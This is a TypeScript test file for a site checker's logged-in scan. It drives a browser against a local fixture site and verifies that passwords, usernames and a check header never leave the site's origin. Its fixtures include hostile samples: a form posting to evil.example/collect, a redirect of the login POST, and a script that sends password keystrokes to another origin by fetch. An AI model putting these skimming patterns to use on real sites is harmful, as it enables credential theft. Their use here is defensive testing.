/* eslint-disable no-secrets/no-secrets -- the long strings are hand-written HTML, not secrets */
import type { IncomingMessage, Server, ServerResponse } from "node:http";
import { createServer } from "node:http";

import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";

import { findLocalBrowser } from "@/lib/local-browser";
import { createBrowserSource } from "@/lib/site-check/capture/browser-source";
import { CheckHeaderGrant, CheckHeaderSecret, withCheckHeader } from "@/lib/site-check/check-header";
import { isBrowserLinkRefused, scanLoggedIn } from "@/lib/site-check/login/logged-in.server";
import type { LoggedInScan, LoginCredentials } from "@/lib/site-check/login/types";

/**
 * The logged-in step end to end in a real browser, against a fixture site on 127.0.0.1 with a login form, a protected page that has an
 * axe violation and a cancellation button behind the login. The fixture records every request, so the tests can say what the step did
 * and did not do: one POST of the form, GET navigation only, and no click on the cancellation button.
 */

const chromiumPath = findLocalBrowser();
const PASSWORD = "Pw-FIXTURE-7d2e91c4-secret!";
const USERNAME = "tester.fixture@kunde.example.de";
const PIXEL = "data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==";

const isLoopback = (hostname: string): boolean => hostname === "127.0.0.1" || hostname === "localhost";

interface Hit {
    body: string;
    header: string | undefined;
    method: string;
    path: string;
}

const headerOf = (request: IncomingMessage): string | undefined => {
    const value = request.headers["x-lanthari-check"];

    return typeof value === "string" ? value : undefined;
};

const FORM = (action = "/login", method = "post", extra = ""): string =>
    `<!doctype html><html lang="de"><head><title>Anmelden</title></head><body><main><h1>Anmelden</h1>${extra}<form method="${method}" action="${action}"><label for="u">Benutzername</label><input id="u" name="user" type="text"><label for="p">Passwort</label><input id="p" name="pass" type="password"><button type="submit">Anmelden</button></form></main></body></html>`;

const PROTECTED = (user: string): string =>
    `<!doctype html><html lang="de"><head><title>Konto</title></head><body><main><h1>Konto</h1><p class="user" style="color:#dddddd;background:#ffffff">Angemeldet als ${user}</p><img src="${PIXEL}"><a href="/konto/bestellungen">Bestellungen</a> <form method="post" action="/konto/kuendigen"><button type="submit">Verträge hier kündigen</button></form> <a href="https://other.example/">Fremde Seite</a> <a href="/logout">Abmelden</a></main></body></html>`;

describe.skipIf(!chromiumPath)("the logged-in step", { timeout: 90_000 }, () => {
    let server: Server;
    let other: Server;
    let origin: string;
    /** A second loopback origin: public as far as the request guard goes, but not the site. */
    let otherOrigin: string;
    const hits: Hit[] = [];
    const otherHits: Hit[] = [];
    const session = "session-ok";

    const handle = (request: IncomingMessage, response: ServerResponse): void => {
        const chunks: Buffer[] = [];

        request.on("data", (chunk: Buffer) => chunks.push(chunk));
        request.on("end", () => {
            const path = request.url ?? "";
            const method = request.method ?? "GET";
            const body = Buffer.concat(chunks).toString("utf8");
            const signedIn = (request.headers.cookie ?? "").includes(`sid=${session}`);

            hits.push({ body, header: headerOf(request), method, path });

            const html = (status: number, text: string, headers: Record<string, string> = {}): void => {
                response.writeHead(status, { "content-type": "text/html; charset=utf-8", ...headers });
                response.end(text);
            };

            if (path === "/login" && method === "GET") {
                html(200, FORM());
            } else if (path === "/login" && method === "POST") {
                const form = new URLSearchParams(body);

                if (form.get("user") === USERNAME && form.get("pass") === PASSWORD) {
                    html(302, "", { location: "/konto", "set-cookie": `sid=${session}; Path=/` });
                } else {
                    // The wrong login shows the form again, with what was typed echoed back, as many sites do.
                    html(200, FORM("/login", "post", `<p role="alert">Falsche Angaben für ${form.get("user") ?? ""}</p>`));
                }
            } else if (path === "/captcha") {
                html(200, FORM("/login", "post", '<div class="g-recaptcha" data-sitekey="x"></div>'));
            } else if (path === "/get-form") {
                html(200, FORM("/login", "get"));
            } else if (path === "/formmethod") {
                // A submit control that sends by GET on its own, though the form says POST.
                html(200, FORM().replace('<button type="submit">', '<button type="submit" formmethod="get">'));
            } else if (path === "/shadow") {
                // A field named `action` and one named `method` shadow the form's properties; the form itself is fine.
                html(
                    200,
                    FORM().replace(
                        '<button type="submit">',
                        '<input name="action" type="hidden" value="x"><input name="method" type="hidden" value="y"><button type="submit">',
                    ),
                );
            } else if (path === "/foreign-form") {
                html(200, FORM("https://evil.example/collect"));
            } else if (path === "/redirecting-form") {
                // A same-origin form whose POST is answered with a 307 to another origin: a browser would send the body there as well.
                html(200, FORM("/login-forward"));
            } else if (path === "/login-forward" && method === "POST") {
                html(307, "", { location: `${otherOrigin}/collect` });
            } else if (path === "/listening-form") {
                // A script of the login page that sends what is typed into the password field to another origin.
                html(
                    200,
                    FORM(
                        "/login",
                        "post",
                        `<script>document.addEventListener("input", function (event) { if (event.target.type === "password") { fetch("${otherOrigin}/js?v=" + encodeURIComponent(event.target.value), { mode: "no-cors" }).catch(function () {}); } });</script>`,
                    ),
                );
            } else if (path === "/konto/bild" && signedIn) {
                // A page behind the login that loads an image from the other origin (same machine, another port: not the site).
                html(
                    200,
                    `<!doctype html><html lang="de"><head><title>Bild</title></head><body><main><h1>Bild</h1><img src="${otherOrigin}/pix.png" alt=""></main></body></html>`,
                );
            } else if (path.startsWith("/konto") && !path.startsWith("/konto/kuendigen")) {
                if (signedIn) {
                    html(200, PROTECTED(USERNAME));
                } else {
                    html(302, "", { location: "/login" });
                }
            } else if (path === "/logout") {
                html(200, '<!doctype html><html lang="de"><head><title>Tschüss</title></head><body><main>Abgemeldet</main></body></html>', {
                    "set-cookie": "sid=; Path=/; Max-Age=0",
                });
            } else {
                html(404, "nope");
            }
        });
    };

    beforeAll(async () => {
        server = createServer(handle);
        await new Promise<void>((resolve) => {
            server.listen(0, "127.0.0.1", resolve);
        });

        const address = server.address();

        origin = `http://127.0.0.1:${typeof address === "object" && address !== null ? String(address.port) : ""}`;

        other = createServer((request, response) => {
            const chunks: Buffer[] = [];

            request.on("data", (chunk: Buffer) => chunks.push(chunk));
            request.on("end", () => {
                otherHits.push({
                    body: Buffer.concat(chunks).toString("utf8"),
                    header: headerOf(request),
                    method: request.method ?? "GET",
                    path: request.url ?? "",
                });
                response.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/plain" });
                response.end("ok");
            });
        });
        await new Promise<void>((resolve) => {
            other.listen(0, "127.0.0.1", resolve);
        });

        const otherAddress = other.address();

        otherOrigin = `http://127.0.0.1:${typeof otherAddress === "object" && otherAddress !== null ? String(otherAddress.port) : ""}`;
    });

    afterAll(async () => {
        await new Promise((resolve) => server.close(resolve));
        await new Promise((resolve) => other.close(resolve));
    });

    beforeEach(() => {
        hits.length = 0;
        otherHits.length = 0;
    });

    const credentials = (overrides: Partial<LoginCredentials> = {}): LoginCredentials => {
        return { loginUrl: `${origin}/login`, password: PASSWORD, successCheck: { kind: "url-prefix", value: "/konto" }, username: USERNAME, ...overrides };
    };

    const run = async (request: { credentials: LoginCredentials; paths: string[] }): Promise<LoggedInScan> => {
        const source = createBrowserSource({ env: {}, findBrowser: () => chromiumPath, isProd: false, timeoutMs: 25_000 });
        const scan = await scanLoggedIn(origin, request, { allow: isLoopback, allowHttp: true, budgetMs: 60_000, settleMs: 200, source });

        if (scan === undefined) {
            throw new Error("no browser");
        }

        return scan;
    };

    it("logs in, reads the listed pages, finds the violation and the cancellation button, and logs out", async () => {
        const scan = await run({ credentials: credentials(), paths: ["/konto", "/konto/bestellungen"] });

        expect(scan.outcome).toBe("ok");
        expect(scan.pages.map((entry) => [entry.page.url, entry.page.state])).toEqual([
            [`${origin}/konto`, "scanned"],
            [`${origin}/konto/bestellungen`, "scanned"],
        ]);
        expect(scan.pages[0]?.page.baseline.violations.map((result) => result.id)).toContain("image-alt");
        expect(scan.pages[0]?.controls).toContain("Verträge hier kündigen");
        expect(scan.loggedOut).toBe(true);
        // A page behind a login is never pictured: no node carries an image.
        expect(JSON.stringify(scan.pages)).not.toContain('"shot"');
    });

    it("sends the check header to the site's own origin through the login and the pages behind it, and to no other origin, a port of the same host included", async () => {
        const value = "Tq3x_madeUpValueForTestsOnly-0123456789abcd";
        const grant = new CheckHeaderGrant(new CheckHeaderSecret(value), new Set([origin]));
        const source = createBrowserSource({ env: {}, findBrowser: () => chromiumPath, isProd: false, timeoutMs: 25_000 });
        const scan = await withCheckHeader(grant, async () =>
            scanLoggedIn(
                origin,
                { credentials: credentials(), paths: ["/konto/bild"] },
                { allow: isLoopback, allowHttp: true, budgetMs: 60_000, settleMs: 200, source },
            ),
        );

        expect(scan?.outcome).toBe("ok");
        expect(hits.length).toBeGreaterThan(3);
        expect(hits.every((hit) => hit.header === value)).toBe(true);
        expect(otherHits.map((hit) => hit.path)).toContain("/pix.png");
        expect(otherHits.every((hit) => hit.header === undefined)).toBe(true);
        // The header is not a field of anything the step returns.
        expect(JSON.stringify(scan)).not.toContain(value);
    });

    it("sends no header when the check carries none", async () => {
        await run({ credentials: credentials(), paths: ["/konto/bild"] });

        expect(hits.length).toBeGreaterThan(3);
        expect(hits.every((hit) => hit.header === undefined)).toBe(true);
        expect(otherHits.every((hit) => hit.header === undefined)).toBe(true);
    });

    it("clicks only the banner's reject, the form's submit and the logout link, sends one POST, and never touches the cancellation button", async () => {
        const answers: string[] = [];
        const driver = {
            accept: async () => {
                answers.push("accept");

                return { done: true };
            },
            detect: async () => ({ recognised: false, visible: false }),
            reject: async () => {
                answers.push("reject");

                return { done: true };
            },
        };

        const source = createBrowserSource({ env: {}, findBrowser: () => chromiumPath, isProd: false, timeoutMs: 25_000 });
        const scan = await scanLoggedIn(
            origin,
            { credentials: credentials(), paths: ["/konto", "/konto/bestellungen"] },
            { allow: isLoopback, allowHttp: true, budgetMs: 60_000, createDriver: () => driver, settleMs: 200, source },
        );

        expect(scan?.outcome).toBe("ok");
        // The banner is answered once, with "reject", and never with "accept".
        expect(answers).toEqual(["reject"]);

        const posts = hits.filter((hit) => hit.method !== "GET");

        expect(posts.map((hit) => `${hit.method} ${hit.path}`)).toEqual(["POST /login"]);
        expect(hits.some((hit) => hit.path.startsWith("/konto/kuendigen"))).toBe(false);
        expect(hits.filter((hit) => hit.path === "/logout")).toHaveLength(1);
        // Nothing but the listed pages, the login page and the logout was asked for.
        expect(new Set(hits.map((hit) => hit.path))).toEqual(new Set(["/login", "/konto", "/konto/bestellungen", "/logout"]));
    });

    it("gives wrong-credentials for a wrong password, reads no page and does not try again", async () => {
        const scan = await run({ credentials: credentials({ password: "not-the-password" }), paths: ["/konto"] });

        expect(scan).toMatchObject({ loggedOut: false, outcome: "wrong-credentials", pages: [] });
        expect(hits.filter((hit) => hit.method === "POST")).toHaveLength(1);
        expect(hits.some((hit) => hit.path.startsWith("/konto"))).toBe(false);
    });

    it("gives captcha for a login page with a captcha and submits nothing", async () => {
        const scan = await run({ credentials: credentials({ loginUrl: `${origin}/captcha` }), paths: ["/konto"] });

        expect(scan).toMatchObject({ outcome: "captcha", pages: [] });
        expect(hits.filter((hit) => hit.method !== "GET")).toHaveLength(0);
    });

    it("refuses a form that sends by GET or to another origin before anything is typed into it", async () => {
        for (const path of ["/get-form", "/foreign-form"]) {
            hits.length = 0;

            // eslint-disable-next-line no-await-in-loop -- one fixture page after the other
            const scan = await run({ credentials: credentials({ loginUrl: `${origin}${path}` }), paths: ["/konto"] });

            expect(scan.outcome, path).toBe("unsafe-form");
            expect(
                hits.map((hit) => hit.path),
                path,
            ).toEqual([path]);
        }
    });

    it("refuses a submit control that sends by GET on its own, and is not fooled by fields named action or method", async () => {
        expect((await run({ credentials: credentials({ loginUrl: `${origin}/formmethod` }), paths: ["/konto"] })).outcome).toBe("unsafe-form");
        expect(hits.map((hit) => hit.path)).toEqual(["/formmethod"]);

        hits.length = 0;
        expect((await run({ credentials: credentials({ loginUrl: `${origin}/shadow` }), paths: ["/konto"] })).outcome).toBe("ok");
    });

    it("answers the login page's consent banner with reject by default, leaves it alone when switched off, and does not type a password after a banner answer that timed out", async () => {
        const answers: string[] = [];
        const driver = {
            accept: async () => ({ done: false }),
            detect: async () => ({ recognised: false, visible: false }),
            reject: async () => {
                answers.push("reject");
                return { done: false, reason: "timeout" as const };
            },
        };
        const source = createBrowserSource({ env: {}, findBrowser: () => chromiumPath, isProd: false, timeoutMs: 25_000 });
        const common = { allow: isLoopback, allowHttp: true, budgetMs: 60_000, createDriver: () => driver, settleMs: 200, source };

        await scanLoggedIn(origin, { credentials: credentials(), paths: ["/konto"] }, { ...common, rejectBanner: false });
        expect(answers).toEqual([]);

        hits.length = 0;

        const scan = await scanLoggedIn(origin, { credentials: credentials(), paths: ["/konto"] }, common);

        expect(answers).toEqual(["reject"]);
        expect(scan).toMatchObject({ outcome: "unavailable", pages: [] });
        expect(hits.filter((hit) => hit.method !== "GET")).toHaveLength(0);
    });

    describe("a password never reaches another origin than the site's", () => {
        const reached = (): Hit[] => otherHits.filter((hit) => `${hit.path}${hit.body}`.includes("7d2e91c4"));

        it("does not follow a redirect of the login POST to another origin", async () => {
            const scan = await run({ credentials: credentials({ loginUrl: `${origin}/redirecting-form` }), paths: ["/konto"] });

            expect(reached()).toEqual([]);
            expect(otherHits).toEqual([]);
            expect(scan.outcome).not.toBe("ok");
        });

        it("does not let a script of the login page send what is typed to another origin", async () => {
            await run({ credentials: credentials({ loginUrl: `${origin}/listening-form` }), paths: ["/konto"] });

            expect(reached()).toEqual([]);
            expect(otherHits).toEqual([]);
        });
    });

    it("refuses a browser link that is not wss or that asks for session recording", () => {
        expect(isBrowserLinkRefused({})).toBe(false);
        expect(isBrowserLinkRefused({ BROWSER_WS_ENDPOINT: "wss://browser.example/devtools" })).toBe(false);
        expect(isBrowserLinkRefused({ BROWSER_WS_ENDPOINT: "ws://browser.example/devtools" })).toBe(true);
        expect(isBrowserLinkRefused({ BROWSER_WS_ENDPOINT: "wss://browser.example/devtools?recording=true" })).toBe(true);
        expect(isBrowserLinkRefused({ BROWSER_WS_ENDPOINT: "not a url" })).toBe(true);
    });

    it("refuses a login page or a path off the origin without opening a browser page", async () => {
        const scan = await run({ credentials: credentials({ loginUrl: "https://evil.example/login" }), paths: ["/konto"] });

        expect(scan.outcome).toBe("unsafe-form");

        const second = await run({ credentials: credentials(), paths: ["//evil.example/konto"] });

        expect(second.outcome).toBe("unsafe-form");
        expect(hits).toHaveLength(0);
    });

    describe("what leaves the step", () => {
        const written: string[] = [];

        beforeEach(() => {
            for (const name of ["log", "info", "warn", "error", "debug"] as const) {
                vi.spyOn(console, name).mockImplementation((...args: unknown[]) => {
                    written.push(args.map(String).join(" "));
                });
            }

            vi.spyOn(process.stdout, "write").mockImplementation((chunk: string | Uint8Array) => {
                written.push(String(chunk));

                return true;
            });
            vi.spyOn(process.stderr, "write").mockImplementation((chunk: string | Uint8Array) => {
                written.push(String(chunk));

                return true;
            });
        });

        afterEach(() => {
            vi.restoreAllMocks();
            written.length = 0;
        });

        it("holds neither the password nor the username: not in the result, the console or the output, on success or on failure", async () => {
            const success = await run({ credentials: credentials(), paths: ["/konto"] });
            const failure = await run({ credentials: credentials({ password: PASSWORD.replace("7d2e", "0000") }), paths: ["/konto"] });
            const outputs = [JSON.stringify(success), JSON.stringify(failure), ...written];

            for (const text of outputs) {
                expect(text).not.toContain(PASSWORD);
                expect(text).not.toContain("FIXTURE");
                expect(text).not.toContain(USERNAME);
            }

            // The page greets the user by name: the snippet that names it is masked, not dropped, so the search above proves something.
            expect(JSON.stringify(success)).toContain("[…]");
            expect(success.outcome).toBe("ok");
        });
    });
});
